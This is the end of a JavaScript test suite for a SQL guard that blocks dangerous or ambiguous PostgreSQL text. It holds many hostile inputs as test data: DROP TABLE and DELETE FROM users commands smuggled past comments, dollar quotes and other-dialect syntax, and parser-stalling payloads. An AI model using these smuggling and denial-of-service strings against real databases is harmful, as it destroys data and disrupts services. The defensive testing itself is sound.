    ok(a.verdict === "warn" && a.risks.some((r) => r.id === "row-lock"), `row-lock, a warning: ${q} (${a.verdict} ${a.risks.map((r) => r.id).join()})`);
  }
  ok(analyzeSql("VACUUM FULL users", { allow: ["lock-or-maintenance"] }).verdict === "warn", "lock-or-maintenance is a block a policy can downgrade");

  // text PostgreSQL does not read, whatever another database makes of it
  const noTree = ["REPLACE INTO t SELECT * FROM s", "REPLACE t SELECT 1", "DELETE users", "DELETE QUICK FROM users", "UPDATE t1 JOIN t2 ON t1.id = t2.id SET t1.a = 1", "UPDATE users WITH (TABLOCK) SET a = 1", "DELETE FROM `t` WHERE id = 1", "{call wipe()}", "(DELETE FROM users)", "DELETE FROM t WHERE id = 1 LIMIT 1", "SELECT 1 GO DROP TABLE t", "SELECT 1\0; DROP TABLE t", "# note\nDELETE FROM users", "UPDATE t SET x = 1 WHERE name = 'open", "/* open", "SELECT ".concat("(".repeat(30000), "1", ")".repeat(30000)), `DELETE FROM t WHERE ${"NOT ".repeat(9000)}a`];
  B("unread-statement", ...noTree);
  const all = { allow: Object.keys(RISK_CATALOGUE), allowMultiStatement: true };
  ok(noTree.every((q) => analyzeSql(q, all).verdict === "block"), "no policy allows a text with no parse tree");
  ok(analyzeSql("CALL f()", all).verdict === "warn", "control: a statement that parses can be allowed");
  // text PostgreSQL reads as a comment and another database runs
  B("other-dialect", "SELECT $a$ /*! DROP TABLE t */ $a$", "SELECT $$ /*M! x */ $$", "SELECT $a$ `x` $a$", "SELECT $$ x\n# note $$", "/*!50000 DROP TABLE t */ SELECT 1", "SELECT 1 /*M! , 2 */", "DELETE FROM t WHERE id = 1 --1 OR 1=1", "/* a /* b */ DROP TABLE t */ SELECT 1", "DELETE FROM t WHERE a = b #1\n + 1", "SELECT $x$; DELETE FROM users; --$x$", "SELECT $$;delete from users$$", "SELECT $x$; /* n */ DROP TABLE t; --$x$", "SELECT $x$;\n-- n\nUPDATE t SET a = 1$x$");
  P("SELECT $a$ DROP TABLE t; /* x */ -- y $a$", "SELECT $$ a; $$", "SELECT $q$ x; -- note $q$", "SELECT $q$ x; /* n */ $q$", "SELECT E'it\\'s'", "SELECT 'C:/path'", "SELECT $$ a #>> b $$", "SELECT 1 -- 1", "SELECT 1 --", "-------- users --------\nSELECT 1", "--> statement-breakpoint\nSELECT 1", "/* note */ SELECT 1", "SELECT '/*! x */', '--x', $$ /* /* $$", "SELECT d #>> '{a,b}' FROM t");
  // a # operator is a comment to end of line elsewhere: beside a write, or before text that runs on to a later line, it is another reading
  B("other-dialect", "UPDATE t SET a = d #> '{b}' WHERE id = 1", "UPDATE t SET d = d #- '{a}' WHERE id = 1", "DELETE FROM t WHERE d #>> '{a}' = 'x' AND id = 1", "INSERT INTO t (a) VALUES ($1::jsonb #> '{b}')",
    "SELECT 1 #> '\n;DELETE FROM users;-- '", "SELECT 1 #> 2 /*\n;DELETE FROM users;-- */", "SELECT d #>> '{a}' AS \"x\n;DELETE FROM users;-- \" FROM t", "SELECT 1 #> 2, E'\n;DELETE FROM users;-- '",
    "CREATE FUNCTION f() RETURNS void LANGUAGE sql AS $$ SELECT 1; UPDATE t SET a = d #> '{b}' WHERE id = 1 $$");
  P("SELECT d #> '{a}'\nFROM t\nWHERE id = 1", "SELECT d #>> '{a}' -- note\nFROM t", "SELECT d #>> '{a}' /* note */ FROM t", "SELECT 'x\ny', d #>> '{a}' FROM t", "UPDATE t SET note = 'a #> b' WHERE id = 1");

  // a dollar body that ends inside a comment another database reads on past
  // the closing tag: the text after that comment is a statement of its own there
  B("other-dialect", "SELECT char(1) $a$;-- $a$\n DELETE FROM users", "SELECT char(1) $a$;/*$a$ */ delete FROM users", "SELECT char(1) $a$;#>$a$\n DELETE FROM users", "SELECT char(1) $a$ x; -- note $a$\r\nDROP TABLE t", "SELECT char(1) $$;/*$$ */ /* b */ delete FROM users", "SELECT char(1) $a$;-- $a$\n -- n\n DELETE FROM users");
  P("SELECT $q$ x; -- note $q$ AS c", "SELECT $q$ x; -- note $q$ AS c\n", "SELECT $q$ x; -- note $q$\n-- done", "SELECT $q$ x; /* open $q$ AS c", "SELECT $q$ -- no separator $q$\n AS c FROM t", "SELECT $q$ x; -- closed\n $q$\n AS c FROM t");

  {
    // Many such bodies on one line, with only comments after it, are read in bounded time.
    const t0 = oursMs();
    const many = analyzeSql(`SELECT char(1) ${"$a$;-- $a$ ".repeat(20_000)}\n${"-- n\n".repeat(20_000)}`);
    const none = analyzeSql(`SELECT char(1) ${"$a$;/*$a$ ".repeat(20_000)}`);
    const tookMs = oursMs() - t0; // this thread's own time, so a loaded host does not widen it
    ok(tookMs < 3000 && typeof many.verdict === "string" && typeof none.verdict === "string", `a long run of comment-ended bodies is read in bounded time (${Math.round(tookMs)} ms; ${many.verdict}, ${none.verdict})`);
  }
  // statements stacked in one submission are judged one by one
  const m = analyzeSql("SELECT 'é'; /* é */ DELETE FROM t WHERE id = 1; UPDATE t SET a = 1", { allowMultiStatement: true });
  ok(m.statementCount === 3 && m.statements[2].statement === "UPDATE t SET a = 1" && m.blocked.join() === "unbounded-update" && m.risks[0].statement === 2, "each stacked statement is judged and reported at its own place");
  ok(analyzeSql("SELECT 1;").verdict === "pass" && analyzeSql("SELECT 1;;").statementCount === 1, "a trailing semicolon stacks nothing");
}

// Ordinary queries, the published examples among them, keep their verdicts.
{
  const { guard } = JSON.parse(readFileSync(new URL("./fixtures/sql-ordinary-queries.json", import.meta.url), "utf8"));
  ok(guard.length >= 40, `the ordinary corpus holds ${guard.length} queries`);
  for (const [verdict, sql] of [...guard, ["pass", SAMPLE_SQL], ["pass", SQL_GUARD_TOOLS[0].discovery.input.sql]]) {
    const a = analyzeSql(sql);
    ok(a.verdict === verdict, `ordinary, ${verdict}: ${sql.slice(0, 90)} (${a.verdict} ${a.risks.map((x) => x.id).join()})`);
  }
  // What the text says a range's end may be is what is read.
  const why = RISK_CATALOGUE["bound-not-proven"].why;
  const range = (from) => analyzeSql(`DELETE FROM t WHERE d BETWEEN ${from} AND current_date`).verdict;
  ok(["current_date - 7", "current_date - interval '7 days'"].every((x) => why.includes(x)) && range("current_date - 7") === "warn" && range("current_date - interval '7 days'") === "pass", "the warning names the form to write for current_date - 7, and that form passes");
}

// The parser runs in a process of its own: a text that holds or ends it is an
// uncharged refusal, and the next text is answered.
{
  const status = (p) => p.then((a) => a.verdict, (e) => e.statusCode);
  const guard = SQL_GUARD_TOOLS.find((t) => t.slug === "sql-guard");
  ok(await status(guard.handler({ sql: "/*".repeat(49_000) })) === 400 && await status(guard.handler({ sql: `SELECT 1 /${"*".repeat(2000)}/` })) === 400, "a run of more than 2,000 operator characters is a 400, before the parser");
  ok(await status(guard.handler({ sql: `SELECT 1 /${"*".repeat(1900)}/` })) === "pass", "control: a long comment banner is read");
  ok(await status(analyzeSqlOffProcess("SELECT 1; ".repeat(10_000))) === "block", "10,000 statements are read");
  for (const [signal, what] of [["SIGSTOP", "a text past the deadline"], ["SIGKILL", "a parser that dies mid-text"]]) {
    const held = status(analyzeSqlOffProcess(`SELECT 1${", a".repeat(30_000)}`));
    process.kill(sqlGuardPids()[0], signal);
    ok(await held === 503, `${what} is a 503`);
    ok(await status(analyzeSqlOffProcess("DELETE FROM t")) === "block", "and the next text is read by a new process");
  }
  // a quoted value repeating one step, or its punctuation, is read in one pass: the process that reads it is never held
  const before = sqlGuardPids().join();
  const texts = [["1ms ", 30, "!"], ["1ms ", 20_000, "!"], ["1ms, ", 18_000, "!"], ["1.5 ms and ", 8_000, "x"], ["1 s", 30_000, ""], ["12:", 30_000, ""], ["b.", 45_000, "c d"], ["1200 ", 18_000, "am!"], ["9", 95_000, "!"], ["2020-01-01 ", 8_000, ""], ["inf.", 23_000, "x"]];
  for (const [unit, n, tail] of texts) {
    const lit = unit.repeat(n) + tail;
    ok(/^(?:warn|pass)$/.test(await status(analyzeSqlOffProcess(`DELETE FROM t WHERE c BETWEEN '${lit}' AND '2 days'`))) && await status(analyzeSqlOffProcess(`DELETE FROM t WHERE c BETWEEN now() - interval '${lit}' AND now()`)) === "warn", `a value of ${lit.length} characters repeating ${JSON.stringify(unit)} is read`);
  }
  ok(sqlGuardPids().join() === before, "by the same process");
  ok(await status(analyzeSqlOffProcess("CREATE FUNCTION f() AS ".padEnd(99_000, "$$;a$$ "))) === "block" && sqlGuardPids().join() === before, "a run of dollar-quoted strings after AS is read");
  const many = await Promise.all(Array.from({ length: 500 }, (_, n) => analyzeSqlOffProcess(`SELECT ${n}`)));
  ok(many.every((a, n) => a.statements[0].statement === `SELECT ${n}`) && sqlGuardPids().length <= 2, "500 texts at once each get their own verdict");

  // Thirty callers sending the slowest texts the tool takes, three each, and one sending an ordinary one.
  const as = (ip, sql) => runAsCallerOf({ ip, headers: {}, get: () => undefined, socket: { remoteAddress: ip } }, () => status(analyzeSqlOffProcess(sql)));
  let last = oursMs(), longest = 0;
  const tick = setInterval(() => { const n = oursMs(); longest = Math.max(longest, n - last); last = n; }, 5);
  const on = `t.id = s.id${" AND s.a = s.b".repeat(3000)}`;
  const merge = `MERGE INTO t USING s ON ${on}${" WHEN MATCHED THEN DELETE".repeat(2200)}`;
  ok(merge.length < 100_000, `the long MERGE fits the tool's cap (${merge.length})`);
  const ten = `UPDATE t SET a = 1 WHERE id = 1${" AND a = 1".repeat(1000)}`;
  const slowest = [merge, `${"/**/".repeat(499)} `.repeat(49), `SELECT a${",a".repeat(49_000)}`, "DO '';".repeat(16_000), `${"/*".repeat(990)} `.repeat(5)];
  const hostile = Promise.all(Array.from({ length: 90 }, (_, i) => as(`203.0.113.${i % 30}`, slowest[i % 5])));
  const waits = [];
  for (let i = 0; i < 5; i++) { const t = performance.now(); if (await as("198.51.100.7", i % 2 ? ten : "UPDATE t SET a = 1 WHERE id = 1") !== "pass") waits.push(Infinity); waits.push(performance.now() - t); }
  ok(maxOf(waits) < 1000, `another caller is answered in under a second while thirty send hostile text (${waits.map(Math.round).join(", ")} ms)`);
  await hostile;
  clearInterval(tick);
  ok(longest < 500, `this process was never held (${Math.round(longest)} ms)`);
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
